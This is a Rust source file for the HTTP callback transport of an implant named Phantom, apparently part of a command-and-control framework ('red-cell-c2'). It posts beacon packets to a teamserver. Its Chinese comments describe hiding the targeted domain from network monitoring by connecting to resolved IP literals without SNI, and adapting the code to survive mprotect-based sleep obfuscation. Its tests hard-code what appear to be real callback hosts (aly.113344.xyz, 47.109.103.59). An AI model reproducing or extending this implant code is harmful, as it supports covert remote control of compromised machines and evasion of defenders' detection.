//! HTTP transport for Phantom callback traffic.
//!
//! 回调地址写域名时，载荷启动后先解析域名，再用解析出的 IP 字面量建立 TLS 连接。
//! rustls 对 IP 字面量不发送 SNI 扩展，链路上看不到被针对的域名；每次重连都会
//! 重新解析（带短缓存），因此 VPS 换 IP 后无需重新生成载荷。

use std::net::{IpAddr, SocketAddr, ToSocketAddrs};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use tracing::{debug, warn};

use crate::config::PhantomConfig;
use crate::error::PhantomError;

/// DNS 解析结果的缓存时长。
///
/// 太短会让每个心跳都多一次 DNS 查询；太长会让换 IP 后的恢复变慢。
/// 连接失败时缓存会立即失效，所以 5 分钟只是“没有失败时”的上限。
const RESOLUTION_CACHE_TTL: Duration = Duration::from_secs(300);

/// URL 未显式写端口时的 HTTPS 默认端口。
const DEFAULT_HTTPS_PORT: u16 = 443;

/// URL 未显式写端口时的 HTTP 默认端口。
const DEFAULT_HTTP_PORT: u16 = 80;

/// 单次回调请求（心跳 / 取任务 / 注册）的整体超时。
///
/// 不设超时时，master 停机而 TCP 半开（SYN 无响应、或响应卡在中途）会让
/// 心跳永久挂起，主循环既拿不到错误也累计不了失败次数，恢复链路形同虚设。
/// 取 10 s：远大于正常内网 RTT，又短于场景 34 的恢复预算（90 s）。
const CALLBACK_REQUEST_TIMEOUT: Duration = Duration::from_secs(10);

/// Returns true if `error` is a pre-connect failure — the packet never left the client.
///
/// Covers: ECONNREFUSED, DNS resolution failures, TCP connect timeouts (blackholed
/// routes), and TLS handshake failures.  In all these cases the server's CTR/seq is
/// unchanged, so callers must not advance local state on retry.
///
/// Deliberately excludes post-connect failures (read timeouts, TCP-reset after ACK,
/// lost responses) where the server may already have consumed the packet
/// (red-cell-c2-1fhji, red-cell-c2-bviim).
fn is_pre_connect_failure(error: &reqwest::Error) -> bool {
    use std::error::Error as StdError;
    // reqwest::Error::is_connect() is true for all errors that prevent the HTTP
    // request body from being transmitted: ECONNREFUSED, DNS failures, connect
    // timeouts, and TLS handshake failures.
    if error.is_connect() {
        return true;
    }
    // Belt-and-suspenders: walk the source chain for an io::Error with
    // ConnectionRefused in case some reqwest build doesn't propagate is_connect().
    let mut src = error.source();
    while let Some(e) = src {
        if let Some(io) = e.downcast_ref::<std::io::Error>() {
            if io.kind() == std::io::ErrorKind::ConnectionRefused {
                return true;
            }
        }
        src = e.source();
    }
    // Final fallback: stable POSIX error text.
    error.to_string().contains("Connection refused")
}

/// 同步 DNS 解析器：所有查询都在调用线程上完成。
///
/// reqwest 默认的 `GaiResolver` 会把域名查询丢进 `tokio::task::spawn_blocking`，
/// 留下一个名为 `tokio-rt-worker` 的阻塞池线程。Phantom 的 mprotect 睡眠要求
/// 保护窗口内进程只有一个线程，否则该线程访问 `[heap]` 会直接 SIGSEGV
/// （VPS 实测：`Thread 2 "tokio-rt-worker" received signal SIGSEGV`）。
/// 这里直接调用 `getaddrinfo`，不创建任何常驻线程。
#[derive(Debug, Clone, Copy, Default)]
struct SyncDnsResolver;

impl reqwest::dns::Resolve for SyncDnsResolver {
    fn resolve(&self, name: reqwest::dns::Name) -> reqwest::dns::Resolving {
        let host = name.as_str().to_owned();
        Box::pin(async move {
            // 端口填 0，真实端口由 hyper 按 URL 补齐。
            let addrs: Vec<SocketAddr> = (host.as_str(), 0u16)
                .to_socket_addrs()
                .map_err(|error| -> Box<dyn std::error::Error + Send + Sync> { Box::new(error) })?
                .collect();
            Ok(Box::new(addrs.into_iter()) as Box<dyn Iterator<Item = SocketAddr> + Send>)
        })
    }
}

/// Stateless HTTP transport wrapper.
#[derive(Debug)]
pub struct HttpTransport {
    /// 复用的 reqwest 客户端（不保留空闲连接）。
    client: reqwest::Client,
    /// 配置里的原始回调 URL。
    ///
    /// 域名场景下只用于日志和 DNS 解析；真正发请求的地址由 [`Self::request_target`]
    /// 按解析结果重建。
    callback_url: String,
    /// 回调地址的拆分结果。
    target: CallbackTarget,
    /// 是否启用“域名先解析、再用 IP 建连”。
    ///
    /// 只在 HTTPS + 固定证书时启用：固定证书时信任锚就是载荷内置的那张证书，
    /// 跳过主机名校验不会降低身份认证强度；系统 CA 场景必须保留严格校验。
    ip_literal_callback: bool,
    /// DNS 解析缓存；锁中毒时按“没有缓存”处理。
    resolved: Mutex<Option<ResolvedAddress>>,
}

/// 回调地址的拆分结果。
#[derive(Debug, Clone)]
struct CallbackTarget {
    /// 主机名（域名或 IP 字面量）。
    host: String,
    /// 目标端口。
    port: u16,
    /// 是否使用 TLS。
    https: bool,
    /// 路径与查询串，保证以 `/` 开头。
    path_and_query: String,
}

/// 一次 DNS 解析的结果。
#[derive(Debug)]
struct ResolvedAddress {
    /// 解析得到的 IP。
    ip: IpAddr,
    /// 解析完成时间，用于判断缓存是否过期。
    resolved_at: Instant,
}

impl CallbackTarget {
    /// 从回调 URL 拆出建连所需字段。
    ///
    /// 只接受 http/https；其他 scheme 说明配置有问题，直接报错而不是静默回退。
    fn parse(raw: &str) -> Result<Self, PhantomError> {
        let url = reqwest::Url::parse(raw)
            .map_err(|error| PhantomError::Transport(format!("invalid callback url: {error}")))?;

        let https = match url.scheme() {
            "https" => true,
            "http" => false,
            other => {
                return Err(PhantomError::Transport(format!(
                    "unsupported callback scheme: {other}"
                )));
            }
        };

        let host = url
            .host_str()
            .ok_or_else(|| PhantomError::Transport("callback url has no host".to_owned()))?
            .to_owned();
        let port = url.port_or_known_default().unwrap_or(if https {
            DEFAULT_HTTPS_PORT
        } else {
            DEFAULT_HTTP_PORT
        });

        let mut path_and_query = url.path().to_owned();
        if path_and_query.is_empty() {
            path_and_query.push('/');
        }
        if let Some(query) = url.query() {
            path_and_query.push('?');
            path_and_query.push_str(query);
        }

        Ok(Self { host, port, https, path_and_query })
    }

    /// 端口是否是该 scheme 的默认端口。
    fn uses_default_port(&self) -> bool {
        if self.https { self.port == DEFAULT_HTTPS_PORT } else { self.port == DEFAULT_HTTP_PORT }
    }

    /// Host 头里使用的主机名：原域名，非默认端口时带端口。
    ///
    /// 连接目标虽然是 IP，但 Host 头仍保留域名，便于服务端按虚拟主机区分。
    fn host_header(&self) -> String {
        if self.uses_default_port() {
            self.host.clone()
        } else {
            format!("{}:{}", self.host, self.port)
        }
    }

    /// 把解析出的 IP 拼回完整 URL。
    fn format_ip_url(&self, ip: IpAddr) -> String {
        // IPv6 字面量放进 URL 必须加方括号，否则冒号会被当成端口分隔符。
        let host = match ip {
            IpAddr::V4(v4) => v4.to_string(),
            IpAddr::V6(v6) => format!("[{v6}]"),
        };
        format!(
            "{}://{}:{}{}",
            if self.https { "https" } else { "http" },
            host,
            self.port,
            self.path_and_query
        )
    }
}

impl HttpTransport {
    /// Build a transport from the current agent configuration.
    ///
    /// If `config.pinned_cert_pem` is set, the provided PEM certificate is added as the only
    /// trusted root so the transport only accepts the pinned teamserver certificate.  When no
    /// pinned cert is configured, the system CA store is used instead.
    pub fn new(config: &PhantomConfig) -> Result<Self, PhantomError> {
        let target = CallbackTarget::parse(&config.callback_url)?;

        // 只有“域名 + HTTPS + 固定证书”才需要 IP 直连：
        // - 回调本来就是 IP 时不会发 SNI，无需改写；
        // - 系统 CA 场景要保留严格主机名校验，不能改成 IP 直连。
        let host_is_ip = target.host.parse::<IpAddr>().is_ok();
        let ip_literal_callback = target.https && config.pinned_cert_pem.is_some() && !host_is_ip;

        // pool_max_idle_per_host(0): background socket tasks would fault during mprotect_sleep; see sleep_obfuscate.rs.
        let mut builder = reqwest::Client::builder()
            .user_agent(&config.user_agent)
            .pool_max_idle_per_host(0)
            .timeout(CALLBACK_REQUEST_TIMEOUT)
            .dns_resolver(Arc::new(SyncDnsResolver));

        if let Some(pem) = &config.pinned_cert_pem {
            let cert = reqwest::Certificate::from_pem(pem.as_bytes()).map_err(|error| {
                PhantomError::Transport(format!("invalid pinned certificate: {error}"))
            })?;
            builder = builder.tls_built_in_root_certs(false).add_root_certificate(cert);
            if ip_literal_callback {
                // 用 IP 建连后，证书 SAN 里的域名与连接目标必然不匹配。
                // 这里放宽的只是主机名匹配；证书本身仍必须是载荷里固定的那张。
                builder = builder.danger_accept_invalid_hostnames(true);
            }
        }

        let client = builder.build().map_err(|error| PhantomError::Transport(error.to_string()))?;

        Ok(Self {
            client,
            callback_url: config.callback_url.clone(),
            target,
            ip_literal_callback,
            resolved: Mutex::new(None),
        })
    }

    /// POST a raw Demon transport packet and return the response body.
    pub async fn send(&self, packet: &[u8]) -> Result<Vec<u8>, PhantomError> {
        let (url, host_header) = self.request_target().await?;
        debug!(url = %url, packet_len = packet.len(), "sending phantom packet");

        let mut request = self.client.post(&url).body(packet.to_vec());
        if let Some(host) = host_header {
            request = request.header(reqwest::header::HOST, host);
        }

        let response = request.send().await.map_err(|error| {
            // 连接失败可能来自缓存的旧 IP；清掉缓存，让下一次心跳重新解析。
            self.invalidate_resolved();
            if is_pre_connect_failure(&error) {
                PhantomError::PreConnectFailure(error.to_string())
            } else {
                PhantomError::Transport(error.to_string())
            }
        })?;

        let status = response.status();
        if !status.is_success() {
            warn!(%status, "teamserver returned non-success status");
            return Err(PhantomError::Transport(format!("teamserver returned HTTP {status}")));
        }

        let body =
            response.bytes().await.map_err(|error| PhantomError::Transport(error.to_string()))?;
        Ok(body.to_vec())
    }

    /// 计算本次请求实际使用的 URL 与 Host 头。
    ///
    /// 未启用 IP 直连时原样使用配置里的 URL，返回 `None` 表示沿用 reqwest 默认 Host。
    async fn request_target(&self) -> Result<(String, Option<String>), PhantomError> {
        if !self.ip_literal_callback {
            return Ok((self.callback_url.clone(), None));
        }

        let ip = match self.cached_ip() {
            Some(ip) => ip,
            None => {
                let ip = self.resolve_ip().await?;
                self.store_ip(ip);
                ip
            }
        };

        Ok((self.target.format_ip_url(ip), Some(self.target.host_header())))
    }

    /// 解析回调域名，优先 IPv4，纯 IPv6 环境再回退。
    ///
    /// 这里故意使用标准库的同步 `ToSocketAddrs`，而不是
    /// `tokio::net::lookup_host`：后者内部走 `spawn_blocking`，会留下阻塞池
    /// 线程，在 mprotect 睡眠期间访问堆导致崩溃。同步解析只发生在需要建连时。
    async fn resolve_ip(&self) -> Result<IpAddr, PhantomError> {
        let addrs =
            (self.target.host.as_str(), self.target.port).to_socket_addrs().map_err(|error| {
                PhantomError::PreConnectFailure(format!("resolve {}: {error}", self.target.host))
            })?;

        let mut fallback_v6 = None;
        for addr in addrs {
            match addr.ip() {
                IpAddr::V4(_) => return Ok(addr.ip()),
                IpAddr::V6(v6) => {
                    if fallback_v6.is_none() {
                        fallback_v6 = Some(IpAddr::V6(v6));
                    }
                }
            }
        }

        fallback_v6.ok_or_else(|| {
            PhantomError::PreConnectFailure(format!("no address for {}", self.target.host))
        })
    }

    /// 读取未过期的缓存 IP。
    fn cached_ip(&self) -> Option<IpAddr> {
        let cache = self.resolved.lock().ok()?;
        cache
            .as_ref()
            .filter(|entry| entry.resolved_at.elapsed() < RESOLUTION_CACHE_TTL)
            .map(|entry| entry.ip)
    }

    /// 写入解析结果。
    fn store_ip(&self, ip: IpAddr) {
        if let Ok(mut cache) = self.resolved.lock() {
            *cache = Some(ResolvedAddress { ip, resolved_at: Instant::now() });
        }
    }

    /// 让缓存立即失效；解析失败或连接失败后调用。
    fn invalidate_resolved(&self) {
        if let Ok(mut cache) = self.resolved.lock() {
            *cache = None;
        }
    }
}

#[cfg(test)]
mod tests {
    use std::error::Error;
    use std::io::{Read, Write};
    use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, TcpListener};
    use std::sync::mpsc;
    use std::thread;

    use super::HttpTransport;
    use crate::config::PhantomConfig;
    use crate::error::PhantomError;

    /// Generate a self-signed PEM certificate for testing.
    fn test_cert_pem() -> String {
        let cert = rcgen::generate_simple_self_signed(["localhost".to_string()])
            .expect("test cert generation");
        cert.cert.pem()
    }

    #[test]
    fn transport_builds_from_default_config() {
        assert!(HttpTransport::new(&PhantomConfig::default()).is_ok());
    }

    #[test]
    fn transport_builds_with_pinned_cert() {
        let config = PhantomConfig { pinned_cert_pem: Some(test_cert_pem()), ..Default::default() };
        assert!(HttpTransport::new(&config).is_ok());
    }

    #[test]
    fn parses_domain_callback_target() {
        let target = super::CallbackTarget::parse("https://aly.113344.xyz:50003/callback?x=1")
            .expect("回调地址应能解析");
        assert_eq!(target.host, "aly.113344.xyz");
        assert_eq!(target.port, 50003);
        assert!(target.https);
        assert_eq!(target.path_and_query, "/callback?x=1");
    }

    #[test]
    fn ip_literal_callback_requires_pinned_cert_and_domain() {
        // 域名 + HTTPS + 固定证书：启用 IP 直连。
        let pinned_domain = PhantomConfig {
            callback_url: "https://aly.113344.xyz:50003/".to_owned(),
            pinned_cert_pem: Some(test_cert_pem()),
            ..Default::default()
        };
        assert!(HttpTransport::new(&pinned_domain).expect("build").ip_literal_callback);

        // 没有固定证书：保留系统 CA 的严格主机名校验，不改写。
        let unpinned_domain = PhantomConfig {
            callback_url: "https://aly.113344.xyz:50003/".to_owned(),
            ..Default::default()
        };
        assert!(!HttpTransport::new(&unpinned_domain).expect("build").ip_literal_callback);

        // 本来就是 IP：不会发 SNI，无需改写。
        let pinned_ip = PhantomConfig {
            callback_url: "https://47.109.103.59:50003/".to_owned(),
            pinned_cert_pem: Some(test_cert_pem()),
            ..Default::default()
        };
        assert!(!HttpTransport::new(&pinned_ip).expect("build").ip_literal_callback);
    }

    #[test]
    fn formats_ipv4_and_ipv6_callback_urls() {
        let target = super::CallbackTarget::parse("https://aly.113344.xyz:50003/cb?x=1")
            .expect("回调地址应能解析");
        assert_eq!(
            target.format_ip_url(IpAddr::V4(Ipv4Addr::new(47, 109, 103, 59))),
            "https://47.109.103.59:50003/cb?x=1"
        );
        assert_eq!(
            target.format_ip_url(IpAddr::V6(Ipv6Addr::LOCALHOST)),
            "https://[::1]:50003/cb?x=1"
        );
    }

    #[test]
    fn host_header_keeps_domain_and_non_default_port() {
        let custom_port = super::CallbackTarget::parse("https://aly.113344.xyz:50003/cb")
            .expect("回调地址应能解析");
        assert_eq!(custom_port.host_header(), "aly.113344.xyz:50003");

        let default_port =
            super::CallbackTarget::parse("https://aly.113344.xyz/cb").expect("回调地址应能解析");
        assert_eq!(default_port.port, 443);
        assert_eq!(default_port.host_header(), "aly.113344.xyz");
    }

    #[tokio::test]
    async fn request_target_rewrites_domain_to_ip_literal() {
        let config = PhantomConfig {
            callback_url: "https://localhost:50003/cb?x=1".to_owned(),
            pinned_cert_pem: Some(test_cert_pem()),
            ..Default::default()
        };
        let transport = HttpTransport::new(&config).expect("build");
        let (url, host) = transport.request_target().await.expect("request target");

        // 不同系统的 localhost 可能先返回 IPv4 或 IPv6；两种写法都必须正确。
        assert!(
            url.starts_with("https://127.0.0.1:50003/cb?x=1")
                || url.starts_with("https://[::1]:50003/cb?x=1")
        );
        // Host 头仍保留原域名与端口。
        assert_eq!(host.as_deref(), Some("localhost:50003"));
    }

    #[test]
    fn resolution_cache_can_be_invalidated() {
        let transport = HttpTransport::new(&PhantomConfig::default()).expect("build");
        let ip = IpAddr::V4(Ipv4Addr::LOCALHOST);
        transport.store_ip(ip);
        assert_eq!(transport.cached_ip(), Some(ip));
        transport.invalidate_resolved();
        assert_eq!(transport.cached_ip(), None);
    }

    #[test]
    fn callback_requests_have_a_bounded_timeout() {
        // 常量本身是唯一可断言的出口：reqwest 不暴露 client 的 timeout 配置。
        // 这里同时验证 transport 能在该配置下正常构建。
        assert_eq!(super::CALLBACK_REQUEST_TIMEOUT, std::time::Duration::from_secs(10));
        HttpTransport::new(&PhantomConfig::default()).expect("build");
    }
    #[test]
    fn transport_rejects_invalid_pinned_cert_pem() {
        // PEM markers are present but the base64 content is malformed.
        // With the rustls backend, reqwest defers PEM parsing to build() time, so the error
        // surfaces there — we just assert that building fails with a Transport error.
        let config = PhantomConfig {
            pinned_cert_pem: Some(
                "-----BEGIN CERTIFICATE-----\n!!!NOT-VALID-BASE64!!!\n-----END CERTIFICATE-----\n"
                    .to_string(),
            ),
            ..Default::default()
        };
        let err = HttpTransport::new(&config).expect_err("invalid PEM should fail");
        assert!(matches!(&err, crate::error::PhantomError::Transport(_)));
    }

    #[tokio::test]
    async fn send_posts_packet_and_returns_response_body()
    -> Result<(), Box<dyn Error + Send + Sync>> {
        let listener = TcpListener::bind(("127.0.0.1", 0))?;
        let address = listener.local_addr()?;
        let (request_tx, request_rx) = mpsc::channel::<Vec<u8>>();

        let server = thread::spawn(move || -> Result<(), Box<dyn Error + Send + Sync>> {
            let (mut stream, _) = listener.accept()?;
            let request = read_http_request(&mut stream)?;
            request_tx.send(request)?;
            write_http_response(&mut stream, b"phantom-ok")?;
            Ok(())
        });

        let transport = HttpTransport::new(&PhantomConfig {
            callback_url: format!("http://{address}/"),
            ..PhantomConfig::default()
        })?;

        let response = transport.send(b"phantom-packet").await?;
        assert_eq!(response, b"phantom-ok");
        assert_eq!(request_rx.recv_timeout(std::time::Duration::from_secs(1))?, b"phantom-packet");

        let server_result = server.join().map_err(|_| "server thread panicked")?;
        server_result?;
        Ok(())
    }

    fn read_http_request(
        stream: &mut std::net::TcpStream,
    ) -> Result<Vec<u8>, Box<dyn Error + Send + Sync>> {
        let mut request = Vec::new();
        let mut buffer = [0_u8; 4096];
        let mut header_end = None;
        let mut content_length = 0_usize;
        let mut sent_100_continue = false;

        loop {
            let read = stream.read(&mut buffer)?;
            if read == 0 {
                break;
            }
            request.extend_from_slice(&buffer[..read]);

            if header_end.is_none() {
                header_end = request
                    .windows(4)
                    .position(|window| window == b"\r\n\r\n")
                    .map(|index| index + 4);
                if let Some(end) = header_end {
                    let headers = std::str::from_utf8(&request[..end])?;

                    if !sent_100_continue
                        && headers.lines().any(|line| {
                            line.split_once(':')
                                .map(|(name, value)| {
                                    name.eq_ignore_ascii_case("expect")
                                        && value.trim().eq_ignore_ascii_case("100-continue")
                                })
                                .unwrap_or(false)
                        })
                    {
                        stream.write_all(b"HTTP/1.1 100 Continue\r\n\r\n")?;
                        sent_100_continue = true;
                    }

                    content_length = headers
                        .lines()
                        .filter_map(|line| {
                            let (name, value) = line.split_once(':')?;
                            name.eq_ignore_ascii_case("content-length").then_some(value.trim())
                        })
                        .next_back()
                        .unwrap_or("0")
                        .parse::<usize>()?;
                }
            }

            if let Some(end) = header_end
                && request.len() >= end + content_length
            {
                break;
            }
        }

        let Some(end) = header_end else {
            return Ok(Vec::new());
        };
        // Same rationale as `e2e_integration::read_http_body`: return the full suffix after
        // headers. `content_length` only gates when we stop reading from the socket; slicing
        // to it can truncate when the declared length is too small but the buffer is full.
        Ok(request[end..].to_vec())
    }

    fn write_http_response(
        stream: &mut std::net::TcpStream,
        body: &[u8],
    ) -> Result<(), Box<dyn Error + Send + Sync>> {
        stream.write_all(
            format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            )
            .as_bytes(),
        )?;
        stream.write_all(body)?;
        Ok(())
    }

    /// Regression test: when a pinned cert is configured, the transport must reject a TLS
    /// server presenting a *different* self-signed certificate — even though both are valid.
    /// Before the fix, `add_root_certificate` augmented the default trust store instead of
    /// replacing it, so a server cert trusted by the system CAs would still be accepted.
    #[tokio::test]
    async fn pinned_cert_rejects_different_server_cert() {
        use std::sync::Arc;
        use tokio::net::TcpListener;

        let _ = rustls::crypto::ring::default_provider().install_default();

        // IP SAN avoids dual-stack ::1 ambiguity; rcgen emits IP SAN for a valid IP string.
        let server_keys = rcgen::generate_simple_self_signed(["127.0.0.1".to_string()])
            .expect("server cert generation");
        let pinned_keys = rcgen::generate_simple_self_signed(["127.0.0.1".to_string()])
            .expect("pinned cert generation");

        // Build a rustls server config using the *server* cert (not the pinned one).
        let server_cert_der =
            rustls::pki_types::CertificateDer::from(server_keys.cert.der().to_vec());
        let server_key_der =
            rustls::pki_types::PrivateKeyDer::try_from(server_keys.key_pair.serialize_der())
                .expect("server key DER");
        let server_tls_config = rustls::ServerConfig::builder()
            .with_no_client_auth()
            .with_single_cert(vec![server_cert_der], server_key_der)
            .expect("server TLS config");
        let acceptor = tokio_rustls::TlsAcceptor::from(Arc::new(server_tls_config));

        // Bind to a random port on localhost.
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("local_addr");

        // Spawn a task that accepts one TLS connection and sends a minimal HTTP response.
        let accept_handle = tokio::spawn(async move {
            if let Ok((stream, _)) = listener.accept().await {
                // The TLS handshake may fail from the server side too — that is fine.
                if let Ok(mut tls_stream) = acceptor.accept(stream).await {
                    use tokio::io::AsyncWriteExt;
                    let _ = tls_stream
                        .write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 2\r\n\r\nok")
                        .await;
                    let _ = tls_stream.shutdown().await;
                }
            }
        });

        // Configure transport to pin the *other* cert (not the one the server presents).
        let config = PhantomConfig {
            callback_url: format!("https://127.0.0.1:{}/", addr.port()),
            pinned_cert_pem: Some(pinned_keys.cert.pem()),
            ..Default::default()
        };
        let transport = HttpTransport::new(&config).expect("transport creation");

        // The send must fail because the server cert doesn't chain to the pinned root.
        let result = transport.send(b"hello").await;
        assert!(result.is_err(), "expected TLS error when server cert != pinned cert");
        let err_msg = format!("{}", result.expect_err("should be error"));
        assert!(
            err_msg.contains("certificate")
                || err_msg.contains("ssl")
                || err_msg.contains("tls")
                || err_msg.contains("error"),
            "error should mention certificate/TLS issue, got: {err_msg}"
        );

        accept_handle.abort();
    }

    /// Verify that when the pinned cert matches the server cert, the connection succeeds.
    #[tokio::test]
    async fn pinned_cert_accepts_matching_server_cert() {
        use std::sync::Arc;
        use tokio::net::TcpListener;

        let _ = rustls::crypto::ring::default_provider().install_default();

        let keys =
            rcgen::generate_simple_self_signed(["127.0.0.1".to_string()]).expect("cert generation");

        let cert_pem = keys.cert.pem();
        let cert_der = rustls::pki_types::CertificateDer::from(keys.cert.der().to_vec());
        let key_der = rustls::pki_types::PrivateKeyDer::try_from(keys.key_pair.serialize_der())
            .expect("key DER");
        let server_tls_config = rustls::ServerConfig::builder()
            .with_no_client_auth()
            .with_single_cert(vec![cert_der], key_der)
            .expect("server TLS config");
        let acceptor = tokio_rustls::TlsAcceptor::from(Arc::new(server_tls_config));

        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("local_addr");

        let accept_handle = tokio::spawn(async move {
            if let Ok((stream, _)) = listener.accept().await {
                if let Ok(mut tls_stream) = acceptor.accept(stream).await {
                    use tokio::io::AsyncWriteExt;
                    let _ = tls_stream
                        .write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 2\r\n\r\nok")
                        .await;
                    let _ = tls_stream.shutdown().await;
                }
            }
        });

        let config = PhantomConfig {
            callback_url: format!("https://127.0.0.1:{}/", addr.port()),
            pinned_cert_pem: Some(cert_pem),
            ..Default::default()
        };
        let transport = HttpTransport::new(&config).expect("transport creation");

        let result = transport.send(b"hello").await;
        assert!(
            result.is_ok(),
            "pinned cert matches server cert — should succeed, got: {result:?}"
        );

        accept_handle.abort();
    }

    /// Regression: ECONNREFUSED must produce `PreConnectFailure`, not `Transport`.
    ///
    /// Verifies the renamed variant and that the source-chain fallback still catches
    /// OS-level connection refused when `is_connect()` may not be set (red-cell-c2-bviim).
    #[tokio::test]
    async fn send_econnrefused_yields_pre_connect_failure() {
        // Bind then immediately drop — the port is closed, so connect → ECONNREFUSED.
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
        let addr = listener.local_addr().expect("local_addr");
        drop(listener);

        let transport = HttpTransport::new(&PhantomConfig {
            callback_url: format!("http://{addr}/"),
            ..PhantomConfig::default()
        })
        .expect("transport creation");

        let result = transport.send(b"test").await;
        assert!(
            matches!(result, Err(PhantomError::PreConnectFailure(_))),
            "expected PreConnectFailure for ECONNREFUSED, got: {result:?}"
        );
    }

    /// Regression: DNS resolution failure must produce `PreConnectFailure`, not `Transport`.
    ///
    /// The `.invalid` TLD is RFC 2606 § 2 reserved and guaranteed to never resolve.
    /// This locks in that non-ECONNREFUSED pre-connect failures (DNS NXDOMAIN) are
    /// classified correctly and do not advance CTR/seq (red-cell-c2-bviim).
    #[tokio::test]
    async fn send_dns_failure_yields_pre_connect_failure() {
        let transport = HttpTransport::new(&PhantomConfig {
            callback_url: "http://this-host-does-not-exist.invalid/".to_string(),
            ..PhantomConfig::default()
        })
        .expect("transport creation");

        let result = transport.send(b"test").await;
        assert!(
            matches!(result, Err(PhantomError::PreConnectFailure(_))),
            "expected PreConnectFailure for DNS failure, got: {result:?}"
        );
    }

    /// Regression: TLS handshake failure must produce `PreConnectFailure`, not `Transport`.
    ///
    /// A raw TCP listener accepts the connection then immediately drops it — the client's
    /// TLS ClientHello goes unanswered and rustls surfaces an EOF-during-handshake error.
    /// reqwest marks this as `is_connect() == true`, so it must classify as
    /// `PreConnectFailure` and not advance CTR/seq (red-cell-c2-4ppud).
    #[tokio::test]
    async fn send_tls_handshake_failure_yields_pre_connect_failure() {
        use tokio::net::TcpListener;

        let _ = rustls::crypto::ring::default_provider().install_default();

        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("local_addr");

        // Accept one TCP connection and immediately drop it — no TLS handshake bytes sent.
        let server = tokio::spawn(async move {
            if let Ok((stream, _)) = listener.accept().await {
                drop(stream);
            }
        });

        let transport = HttpTransport::new(&PhantomConfig {
            callback_url: format!("https://127.0.0.1:{}/", addr.port()),
            ..PhantomConfig::default()
        })
        .expect("transport creation");

        let result = transport.send(b"test").await;
        assert!(
            matches!(result, Err(PhantomError::PreConnectFailure(_))),
            "expected PreConnectFailure for TLS handshake failure, got: {result:?}"
        );

        server.abort();
    }
}
